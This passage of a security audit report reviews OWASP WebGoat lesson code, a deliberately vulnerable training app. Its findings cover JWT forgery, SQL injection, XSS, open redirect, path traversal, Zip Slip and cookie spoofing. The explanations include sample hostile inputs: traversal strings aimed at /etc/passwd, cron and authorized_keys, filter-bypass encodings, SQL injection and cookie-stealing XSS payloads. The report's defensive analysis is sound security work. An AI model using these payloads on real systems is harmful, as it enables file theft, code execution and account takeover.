- **Explanation**: In `newToken`, an expired access token is not rejected; the user claim is silently recovered from the thrown exception's claims and the flow proceeds as if the token were valid. An attacker who steals (or replays) an arbitrarily old access token can use it together with any currently valid refresh token to obtain fresh access tokens. This defeats token expiry entirely and, combined with the fact that refresh tokens are not bound to the user in the token, allows minting tokens for any user name claimed in the old token.

### [MEDIUM] Refresh tokens not bound to user or client (token substitution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131-133`
- **CWE**: CWE-287
- **Evidence**:
```
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: Refresh tokens are stored in a single static, unauthenticated list and are never associated with the user or session that was issued them. Any valid refresh token presented with *any* (e.g., stolen or expired) JWT results in new access+refresh tokens for the user named in that JWT. An attacker holding Jerry's refresh token plus a leaked expired JWT for Tom can obtain fully valid tokens for Tom — a broken authentication/session-management flaw enabling privilege escalation between accounts.

### [LOW] Refresh token generated with non-cryptographic randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76-77`
- **CWE**: CWE-330
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
validRefreshTokens.add(refreshToken);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` is backed by `java.util.Random`, not a CSPRNG, and restricts the alphabet to 26 letters. Tokens are predictable given partial state/time information and the effective entropy is below what a 20-character token implies. A cryptographic generator (`SecureRandom`-backed, e.g. `randomAlphanumeric` with a `SecureRandom` seed source) should be used for security tokens.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signed with low-entropy secret from a hardcoded dictionary
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is one of only five hardcoded dictionary words, Base64-encoded. An attacker who obtains any token issued by `getSecretToken()` (line 43-57, e.g. from the publicly reachable `/JWT/secret/gettoken` endpoint) can brute-force the key offline against just 5 candidates (or a standard wordlist), recovering `JWT_SECRET`. With the secret known, the attacker can forge arbitrary JWTs — including setting `username` to `WebGoat` — and pass the authentication check in `login()` (line 70), fully impersonating users. The key space is so small that the cryptographic protection of the token is effectively nil.

### [LOW] Unauthenticated JWT minting endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:43-57`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
@RequestMapping(path = "/JWT/secret/gettoken", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getSecretToken() {
  return Jwts.builder()
      .setIssuer("WebGoat Token Builder")
      ...
      .claim("Role", new String[] {"Manager", "Project Administrator"})
      .signWith(SignatureAlgorithm.HS256, JWT_SECRET)
      .compact();
}
```
- **Explanation**: The endpoint issues signed tokens claiming privileged roles (`Manager`, `Project Administrator`) for a fixed subject without any authentication or authorization check. Any unauthenticated caller can obtain a validly signed token bearing privileged role claims, which is a broken-access-control primitive if any consumer of these tokens makes authorization decisions based on the `Role` claim.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:56
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The HS512 signing key is a static, Base64-encoded dictionary word (`victory`) committed to source. Any attacker who obtains the source (or brute-forces/guesses the key, or decodes a token and verifies guesses offline) can forge arbitrary tokens. In `resetVotes` (lines 200–207) the authorization decision is based solely on the attacker-controlled `admin` claim: forging a token with `admin: true` and any valid `user` claim grants admin privileges to reset all votes. The same forged token also grants full voting rights in `vote()` and access to `UserView` data in `getVotes()`.

### [HIGH] Broken authorization via substring match on username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:111
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: The user check uses `String.contains()` on a concatenated string instead of comparing against a set of exact usernames. Any substring of `"TomJerrySylvester"` is accepted as a valid user, e.g. `?user=e`, `?user=om`, `?user=JerrySyl`. An attacker can log in as a nonexistent user (or impersonate a real one via a substring) and receive a signed `access_token` cookie, then pass the `validUsers.contains(user)` checks in `getVotes` (line 144) and `vote` (line 180) to access authenticated functionality — a complete authentication bypass for this endpoint.

### [LOW] Session cookie missing HttpOnly and Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:120
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is set without `HttpOnly` or `Secure` flags. A successful XSS can read and exfiltrate the bearer token via JavaScript, and the cookie may be transmitted over plaintext HTTP, allowing interception and session hijacking.

### [LOW] JWT tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:112
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The token sets no `exp` (expiration) claim, so a stolen token remains valid indefinitely — there is no server-side session or revocation mechanism. Additionally, the `iat` is set 10 days in the future rather than `now`, which is a timestamp logic error. A leaked token grants permanent access to voting functionality until the application's static key changes.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:70-76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the JWT header (which the client fully controls) and concatenated into a SQL query without parameterization or sanitization. An attacker can craft a token whose `kid` contains SQL injection payload (e.g., `' OR '1'='1` or a UNION SELECT) to make the resolver return an attacker-chosen signing key. Since the attacker then knows the key, they can forge a validly signed JWT with `username: Tom`, bypassing the signature check entirely and triggering the privileged action (`resetVotes`) as another user. Beyond authentication bypass, depending on the underlying database the injection may allow reading or modifying arbitrary tables (`jwt_keys` or other schema data). The query must use a `PreparedStatement` with a bound parameter, and the `kid` should be validated (e.g., against a strict allowlist format) before use.

### [LOW] Reflection of raw SQL exception message to the user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:81-88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
...
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException` message is returned verbatim in the HTTP response. SQL error messages typically include the database product, table/column names, and fragments of the failing query, giving an attacker direct feedback that facilitates refining the SQL injection described above (classic error-based SQLi oracle). Exceptions should be logged server-side and a generic error returned to the client.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Admin password written to logs (Sensitive Information Exposure in Log File)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor generates the admin password and then writes it to the application log in merely Base64-encoded (reversible, not encrypted) form. Any attacker or user who can read the application logs — via a log-viewing endpoint, log aggregation system, shared log file, or the intentionally exposed log output in this lesson — obtains the "Admin" credential by simply decoding the Base64 string (`base64 -d`). They can then POST to `/LogSpoofing/log-bleeding` with `username=Admin` and the recovered password to pass the check at line 43, i.e., gain admin-level success in the application. Credentials should never be logged, even encoded; the log statement is the sole reason the "secret" is compromised.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML injection / XSS via unsanitized `username` in attack result output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The user-controlled `username` is converted from newlines to `<br/>` HTML tags and echoed back verbatim in the `AttackResult` output, which the WebGoat client renders as HTML (the newline→`<br/>` conversion only makes sense if the value is inserted into the DOM as markup). The only filtering is a blocklist for the literal strings `<p>` and `<div>`; all other HTML is permitted, so an attacker can supply e.g. `admin\n<img src=x onerror=alert(document.cookie)>` or `<script>...</script>` and have arbitrary markup/JavaScript injected into the rendered response. Because the blocklist is trivially bypassed (case variants, other tags, attribute-based payloads), the "sanitization" provides no real protection. The impact is reflected XSS/HTML injection in the context of the application session. Additionally, the success condition at line 31 is broken: `indexOf` returns `-1` when a token is absent, so `-1 < indexOf("admin")` succeeds without any `<br/>` injection at all, meaning the intended control is also a logic failure — reinforcing that no effective validation of the reflected value exists.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password-derived hash computed with fast, static-salted digest and exposed to admins
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (CWE-759 / CWE-328 related)
- **Evidence**:
```java
  protected String genUserHash(String username, String password, String passwordSalt)
      throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
  }
```
- **Explanation**: The class derives a "user hash" directly from the user's plaintext password using a single fast SHA-256 pass with a static, predictable salt (the code comment itself acknowledges the salt is static and short). The resulting hash is stored on the object (with a public Lombok `@Getter`) that is explicitly "intended to provide a display version of WebGoatUser for admins to view user attributes", meaning the password-derived hash is rendered/returned to admin clients. An attacker who obtains any of these displayed hashes (e.g., a compromised or malicious admin account, an admin API response, or leaked admin view) can perform fast offline dictionary/brute-force attacks to recover the original password — SHA-256 is unsuitable for password storage compared to a memory-hard KDF (bcrypt/Argon2/PBKDF2 with per-user random salts). Recovered passwords enable account takeover, especially via credential stuffing. Additionally, the `catch` block silently swallows exceptions and populates the hash field, but the primary issue is the weak password hashing scheme combined with exposure of the hash.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded cryptographic salt constants
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-759 (Use of a One-Way Hash without a Salt) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: Static, hardcoded salt values are defined in source and shared across all users of the application. Any password hashing that uses these constants produces identical, predictable hashes for the same password, enabling precomputed rainbow-table/dictionary attacks and detection of identical passwords across accounts. If these constants leak (they are in the shipped artifact and visible in source), attackers can precompute hashes offline. Note: this appears in an OWASP WebGoat lesson where the weak salt is intentionally part of the exercise; impact is limited to the lesson's own demo accounts, hence LOW severity.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation endpoint (broken access control / mass assignment)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862 (Missing Authorization), CWE-915 (Mass Assignment)
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `POST /access-control/users` and `POST /access-control/users-admin-fix` endpoints save an attacker-supplied `User` object directly with `userRepository.save(newUser)` without any authentication/authorization check (unlike `usersFixed`, which checks `currentUser.isAdmin()`). The `User` entity is bound wholesale from the request body, so any unauthenticated caller can create an arbitrary account — including setting the `isAdmin` flag via mass assignment — and thereby gain admin privileges in the application.

### [MEDIUM] Exposure of all user accounts including password salt/hash data without access control
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
  ...
}

@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: `GET /access-control/users` (both the HTML view and the JSON service) returns the full user list to any caller, with no authentication or admin check, and constructs `DisplayUser` objects seeded with the password salt (`PASSWORD_SALT_SIMPLE`). This leaks account usernames and password-derivation material (salted password data) for every user, enabling offline password cracking and targeted attacks.

### [LOW] Hardcoded password salt constants
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:7-8`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_ADMIN;
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_SIMPLE;
```
- **Explanation**: The password salts (both the regular and the admin variant) are hardcoded constants in the source, imported statically here and used to derive user credential data returned by the API. Since salts are static, identical passwords produce identical hashes and an attacker who knows the constants (e.g., via the leaked API responses above or source code) can precompute dictionaries to crack user and admin passwords offline.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any allow-list or scheme/host validation. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` that triggers a genuine 302 redirect to an attacker-controlled site. Because the redirect originates from the trusted application's domain, it can be abused for phishing (victims land on a fake login page after clicking a legitimate-looking URL), for stealing OAuth/SSO tokens when the endpoint is used as a `redirect_uri`, or for bypassing URL filters that rely on referer/origin checks. The fix is to validate the target against a strict allow-list of trusted hosts/schemes before issuing the redirect (or drop the parameter entirely if it is only needed for the lesson UI).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal in File Upload via User-Controlled Filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
  39      public AttackResult uploadFileHandler(
  40          @RequestParam("uploadedFile") MultipartFile file,
  41          @RequestParam(value = "fullName", required = false) String fullName,
  42          @CurrentUsername String username) {
  43        return super.execute(file, fullName, username);
  44      }
```
- **Explanation**: The `fullName` request parameter is accepted from the client with no validation or sanitization and is passed to `execute()`, which (in `ProfileUploadBase`) uses it to construct the destination path of the uploaded file. An attacker can supply a value containing traversal sequences, e.g. `fullName=../../../etc/passwd` or `..%2F..%2Fwebgoat%2F...`, causing the uploaded file to be written to an arbitrary location reachable by the server process. Depending on how the stored path is later resolved (see the companion `getProfilePicture` endpoint reading from the same directory), the attacker can also read back arbitrary files via traversal when the profile picture is fetched. Impact includes arbitrary file write (potentially achieving remote code execution by overwriting configuration or executable content) and arbitrary file read. The fix is to canonicalize and verify the resolved destination path stays within the intended upload directory (and reject/strip path separators from `fullName`) before writing the file.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Arbitrary file write via path traversal in upload file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22 (CWE-24)
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is fully attacker-controlled and is used unsanitized as the file name inside `new File(uploadDirectory, fullName)`. No validation or canonicalization check is performed *before* the file is created and written; the `attemptWasMade()`/`solvedIt()` checks (lines 55, 78-94) only run **after** the write has already happened, so they detect the traversal but do not prevent it. By supplying e.g. `fullName=../../../../../../../etc/passwd` (Linux) or `..\\..\\tomcat\\webapps\\shell.jsp` (Windows/Tomcat), an attacker escapes the per-user upload directory and creates or overwrites arbitrary files with the contents of the uploaded multipart file. Writing into webapp or cron/config directories typically leads to remote code execution or privilege escalation. The subsequent success/failure feedback also leaks the canonical path of the written file, aiding exploitation.

### [MEDIUM] Path traversal in user-specific upload directory construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
```
- **Explanation**: `username` is passed into `execute(...)` as a plain `String` and concatenated directly into the directory path without validation or sanitization. If the username is attacker-controlled (e.g., taken from a request parameter/registration field by the calling lesson endpoint rather than a trusted server-side identity), a value like `../../otherUser` or `../../webapps` makes directory creation (`Files.createDirectories`, line 74) and the recursive delete (`FileSystemUtils.deleteRecursively`, line 72) operate outside the intended `webGoatHomeDirectory` base. The recursive delete is especially dangerous: a crafted username pointing at an existing directory causes arbitrary directory trees on the server to be deleted (denial of service / data destruction), and directory creation outside the base enables staging of attacker-influenced paths elsewhere on the filesystem.

### [LOW] Internal exception message disclosed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:63-64`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (IOException e) {
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is returned in the attack result output shown to the user. Failed filesystem operations on Java typically embed absolute server paths (e.g., `java.io.IOException: ... /home/webgoat/... (No such file or directory)`), leaking the server's filesystem layout and the location of `webGoatHomeDirectory`. This information disclosure makes the path-traversal primitives above significantly easier to exploit, since the attacker can calibrate the number of `../` segments needed.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal via bypassable blacklist sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-23
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal in the upload path is removing the literal string `"../"` from the user-controlled `fullName` parameter. This blacklist approach is trivially bypassable because removing `"../"` can itself reconstruct a traversal sequence: an attacker submits `fullName=....//....//etc/passwd` or `..././..././etc/passwd`, and after the `replace` call the string collapses into `../../../etc/passwd`. Alternatively, on some platforms `..\\` or mixed separators (`..%5C` decoded to `..\`) evade the filter entirely. The unsanitized-in-spirit value is then passed to `execute()` (in `ProfileUploadBase`), which uses it as the destination filename under the WebGoat home directory, allowing an attacker to write uploaded files to arbitrary locations reachable by the server process (e.g., overwriting configuration, writing into web-served directories, or planting files that get executed). Impact: arbitrary file write / remote code execution depending on deployment context. The correct fix is to normalize the path (`Path.normalize()`) and verify the resolved canonical path remains within the intended base directory, rather than stripping traversal tokens.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal / arbitrary file read via URL-encoded bypass in picture retrieval
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-23 (Path Traversal: Relative Path Traversal)
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the *raw* query string (`request.getQueryString()`), which is not URL-decoded, while `request.getParameter("id")` returns the *decoded* value. An attacker can therefore bypass the filter by percent-encoding the traversal sequence, e.g. `GET /PathTraversal/random-picture?id=..%2F..%2F..%2Fetc%2Fpasswd%00` style payloads such as `id=..%2f..%2f..%2f..%2f..%2fetc%2fsomething` (each `../` sent as `..%2f` contains no literal `..` or `/` in the raw query string). The decoded `id` is then concatenated directly into `new File(catPicturesDirectory, id + ".jpg")`, allowing reads outside the intended directory. Since `File` resolves `..` segments, an attacker can read arbitrary files with a `.jpg` suffix anywhere on the filesystem — including the `path-traversal-secret.jpg` file written to the parent directory — and the contents are returned in the response body. This is a directory-traversal file-read vulnerability (the file extension suffix limits which files can be read, but sensitive data such as the secret file and any `.jpg` assets outside the web root are fully exposed, and on some systems additional techniques apply).

### [MEDIUM] Directory listing disclosure of arbitrary filesystem paths on 404
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-548 (Exposure of File or Directory Information)
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the resolved file does not exist, the endpoint returns a listing of all files in the resolved file's *parent directory* in the response body. Combined with the path-traversal bypass above (URL-encoded `../` sequences in `id`), an attacker can enumerate the contents of any directory on the server reachable by the application user (e.g. `?id=..%2f..%2fsome%2fdir%2fnonexistent`), disclosing file names, uploaded user data, configuration file names, and application structure. This information leakage significantly aids further exploitation of the traversal vulnerability.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unsanitized ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (Path Traversal) / CWE-409 (Improper Handling of Highly Compressed Data / Zip Bomb context — here Zip Slip)
- **Evidence**:
```java
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: The ZIP entry name (`e.getName()`) is used directly as a relative path inside the temporary extraction directory without any validation (no check that the canonical path of `f` starts with `tmpZipDirectory`). An attacker crafts a ZIP archive containing an entry named e.g. `../../../../etc/cron.d/pwn`, `../../webapps/shell.jsp`, or `../../../.ssh/authorized_keys`. When the archive is uploaded to `/PathTraversal/zip-slip`, `Files.copy` writes the entry contents outside the intended directory with `REPLACE_EXISTING`, overwriting arbitrary files writable by the application process. Impact includes remote code execution (overwriting startup scripts, cron jobs, JSP/webshell placement), privilege escalation, or destruction of application data. The mitigation is to validate `f.getCanonicalPath().startsWith(tmpZipDirectory.getCanonicalPath() + File.separator)` (or use `Path.normalize()` and verify containment) before copying. Note this code is intentionally vulnerable (it is the WebGoat Zip Slip lesson), but it is nonetheless a real, exploitable path traversal in the shown code.

### [MEDIUM] Path traversal in upload destination via attacker-controlled original filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled (the client sets the multipart filename header) and may contain path traversal sequences such as `../../../../tmp/evil.zip` or even absolute paths, depending on the servlet container. `Path.resolve()` with a traversal sequence escapes the temp directory, so the raw uploaded file content is written to an attacker-chosen location on the filesystem. This allows overwriting files writable by the application process (e.g., configuration, scripts) leading to potential code execution. The filename should be sanitized to a bare name (e.g., `Paths.get(filename).getFileName()` with validation) or a server-generated random name should be used instead.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Client-controlled cookie used for authentication without cryptographic integrity protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-287
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The sole authentication factor in `cookieLoginFlow` is the value of the `spoof_auth` cookie, which is fully attacker-controlled (cookies can be set by the client, e.g., via `document.cookie` or an intercepting proxy). The cookie is merely decoded (via `EncDec.decode`) and the resulting username is accepted as the authenticated identity; there is no server-side session, no signature/MAC, and no secret binding the cookie to the server. An attacker who learns or reverse-engineers the reversible encoding scheme used by `EncDec` can craft a cookie that decodes to `tom` and bypass the credential check entirely (the credential flow at line 66 deliberately blocks logging in as `tom` with the password, but the cookie flow at line 96 grants success for `tom`). Authentication state must never be derived from an unauthenticated, client-supplied value; it should be backed by a cryptographically signed, server-issued session token.

### [LOW] Hardcoded plaintext credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid username/password pairs (including `admin`/`admin`) are hard-coded in source in plaintext. Anyone with access to the source or the compiled artifact (e.g., via decompilation) can extract these credentials and use them to pass the credential-check branch of `credentialsLoginFlow`. Credentials should be stored externally (e.g., hashed in a secrets store/database), never embedded in code.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie values protected by trivially reversible encoding instead of cryptography (cookie forgery)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```java
public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
}

public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
}
```
- **Explanation**: The "protection" of the cookie is just `base64(hex(reverse(value + SALT)))` — a deterministic, fully reversible transformation with no keyed MAC, no encryption, and no integrity check. The secret `SALT` is embedded inside every emitted cookie, so an attacker who captures a single legitimate cookie can recover it: base64-decode, hex-decode, reverse the string, and the salt is right there appended to the plaintext (the salt length of 10 is also trivially guessable from the code/known scheme). With the salt and algorithm known, the attacker can forge arbitrary cookie values (e.g., impersonating another user or an admin role) that decode as valid, completely defeating any authorization decision based on this cookie. This is a textbook use of homegrown "encoding as encryption"; a signed cookie (HMAC) or server-side session identifier should be used instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
return executeSqlInjection(connection, query, usedUnion);
...
ResultSet results = statement.executeQuery(query);
```
